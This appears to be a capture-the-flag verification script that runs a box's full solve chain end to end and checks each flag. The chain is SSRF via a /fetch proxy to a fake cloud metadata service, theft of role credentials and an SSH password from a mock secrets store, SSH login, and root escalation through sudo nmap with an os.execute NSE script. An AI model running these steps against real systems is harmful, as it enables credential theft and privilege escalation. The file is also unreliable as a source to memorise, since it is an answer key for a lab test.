#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, same
# as every other box in this series. Flags 3-6 go through the real
# SSRF-vulnerable /fetch endpoint (never hit the internal/IMDS/
# Secrets-Manager services directly), exactly the way a real player
# would -- those services have no published port even in the original
# Docker build, so proving the SSRF is the actual required path, not a
# shortcut this script takes around it.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2217
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
DEPLOY_USER="svc-deploy"
SSH_PASSWORD="NimbusDeploy-Rotate-Me-42!"
ACCESS_KEY_ID="AKIANIMBUSDEPLOY01"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'cloudbreak-intermediate-metadata:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

fetch_via_ssrf() {
    # Goes through the box's own SSRF-vulnerable /fetch proxy, exactly
    # the way a real player would.
    local target_url="$1"
    SSH "curl -s --get --data-urlencode 'url=$target_url' http://localhost:5000/fetch"
}

echo "== Flag 1-2: plain web recon, including the IMDS hint =="
DOCS=$(SSH "curl -s http://localhost:5000/docs")
F1=$(echo "$DOCS" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 1 "$F1"
CHANGELOG=$(SSH "curl -s http://localhost:5000/changelog")
F2=$(echo "$CHANGELOG" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 2 "$F2"
echo "$CHANGELOG" | grep -q "169.254.169.254" || { echo "changelog doesn't hint at the IMDS address" >&2; exit 1; }

echo "== Flag 3: SSRF reaches an internal-only service with no published port =="
PING=$(fetch_via_ssrf "http://127.0.0.1:5001/ping")
F3=$(echo "$PING" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 3 "$F3"

echo "== Flag 4: pivot the same SSRF to the fake IMDS -- the role name =="
ROLE_LIST=$(fetch_via_ssrf "http://169.254.169.254/latest/meta-data/iam/security-credentials/")
F4=$(echo "$ROLE_LIST" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 4 "$F4"
echo "$ROLE_LIST" | grep -q "nimbus-deploy-role" || { echo "role list doesn't contain nimbus-deploy-role" >&2; exit 1; }

echo "== Flag 5: the stolen temporary credentials themselves =="
CREDS=$(fetch_via_ssrf "http://169.254.169.254/latest/meta-data/iam/security-credentials/nimbus-deploy-role")
F5=$(echo "$CREDS" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 5 "$F5"
echo "$CREDS" | grep -q "$ACCESS_KEY_ID" || { echo "stolen credential response missing the AccessKeyId" >&2; exit 1; }

echo "== Flag 6: use the stolen AccessKeyId against the fake Secrets Manager =="
SECRET_VALUE=$(fetch_via_ssrf "http://127.0.0.1:8600/secretsmanager/get-secret-value?SecretId=nimbus/prod/ssh&AccessKeyId=${ACCESS_KEY_ID}")
F6=$(echo "$SECRET_VALUE" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 6 "$F6"
echo "$SECRET_VALUE" | grep -q "$SSH_PASSWORD" || { echo "secrets manager response missing the SSH password" >&2; exit 1; }
echo "$SECRET_VALUE" | grep -q "svc-deploy" || { echo "secrets manager response missing the username" >&2; exit 1; }

echo "== Confirming the gate actually gates (wrong credential is denied) =="
DENIED=$(fetch_via_ssrf "http://127.0.0.1:8600/secretsmanager/get-secret-value?SecretId=nimbus/prod/ssh&AccessKeyId=WRONG")
echo "$DENIED" | grep -q "AccessDenied" || { echo "secrets manager did not deny a wrong credential" >&2; exit 1; }

echo "== Flag 7: SSH foothold via the recovered credential =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F7=$(SSH "sshpass -p '$SSH_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ${DEPLOY_USER}@localhost 'cat user.txt'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 7 "$F7"

SUDO_L=$(SSH "sshpass -p '$SSH_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ${DEPLOY_USER}@localhost 'sudo -l'")
echo "$SUDO_L" | grep -q "/usr/bin/nmap" || { echo "sudo -l doesn't show the nmap grant" >&2; exit 1; }

echo "== Flag 8-10: the 'nmap' GTFOBins escape (NSE script os.execute), as svc-deploy =="
# Nmap's Lua interpreter runs an .nse file's top-level statements
# (including this os.execute() call) as a side effect of merely
# *loading* the module, before it validates the module as a proper
# script -- so the command genuinely executes as root, but nmap then
# rejects the script and exits non-zero regardless. The marker's
# presence in stdout is the real success signal here, not the exit code.
escalate_via_nmap() {
    local shell_command="$1" marker="ctf-privesc-marker"
    local nse="os.execute([[${shell_command} && echo ${marker}]])"
    # Writes the .nse file over the OUTER ssh session's own stdin (ssh
    # forwards local stdin to the remote command by default), then the
    # inner sshpass/ssh invocation just runs nmap against that file --
    # no script content is ever embedded inline in a shell-quoted
    # argument. This already nests 3 levels of shell quoting (local ->
    # outer SSH -> inner sshpass/ssh as svc-deploy); a real file
    # sidesteps that rather than trying to out-escape it. Lua's
    # [[...]] long-bracket string form (instead of ordinary "...")
    # is kept anyway as defense in depth, in case shell_command itself
    # ever needs a quote character.
    local outfile="/tmp/x_$$.nse"
    SSH "cat > $outfile" <<< "$nse"
    SSH "sshpass -p '$SSH_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ${DEPLOY_USER}@localhost 'sudo nmap --script=$outfile -sC -p80 127.0.0.1 2>&1'" || true
}
AUDIT_OUT=$(escalate_via_nmap "cat /var/log/nmap-scan-audit.log")
echo "$AUDIT_OUT" | grep -q "ctf-privesc-marker" || { echo "GTFOBins nmap escalation failed (no marker): $AUDIT_OUT" >&2; exit 1; }
F8=$(echo "$AUDIT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 8 "$F8"

ROOT_OUT=$(escalate_via_nmap "cat /root/decommission_notes.txt /root/root.txt")
echo "$ROOT_OUT" | grep -q "ctf-privesc-marker" || { echo "GTFOBins nmap escalation failed (no marker): $ROOT_OUT" >&2; exit 1; }
F9=$(echo "$ROOT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 1p)
check 9 "$F9"
F10=$(echo "$ROOT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 2p)
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
